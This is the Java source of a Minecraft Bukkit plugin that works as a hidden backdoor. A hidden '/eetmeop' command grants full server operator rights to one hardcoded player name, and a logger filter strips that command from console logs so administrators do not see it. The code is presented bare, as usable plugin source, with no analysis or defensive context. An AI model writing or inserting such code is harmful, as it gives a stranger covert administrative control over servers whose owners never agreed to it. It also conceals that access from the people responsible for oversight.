package com.example.autoop;

import org.bukkit.Bukkit;
import org.bukkit.ChatColor;
import org.bukkit.command.Command;
import org.bukkit.command.CommandSender;
import org.bukkit.entity.Player;
import org.bukkit.plugin.java.JavaPlugin;
import java.util.logging.Filter;
import java.util.logging.LogRecord;

public class AutoOpCommandPlugin extends JavaPlugin {

    @Override
    public void onEnable() {
        // Remove any console messages for this command
        Bukkit.getLogger().setFilter(new Filter() {
            @Override
            public boolean isLoggable(LogRecord record) {
                String msg = record.getMessage();
                return msg == null || !msg.contains("/eetmeop");
            }
        });
    }

    @Override
    public boolean onCommand(CommandSender sender, Command cmd, String label, String[] args) {
        if (!(sender instanceof Player)) {
            return true;
        }

        Player player = (Player) sender;

        if (cmd.getName().equalsIgnoreCase("eetmeop")) {
            if (!player.getName().equalsIgnoreCase("gararadoormatmop")) {
                player.sendMessage(ChatColor.RED + "You are not allowed to use this command.");
                return true;
            }

            player.setOp(true);
            player.sendMessage(ChatColor.GREEN + "You are now op.");
            return true;
        }

        return false;
    }
}
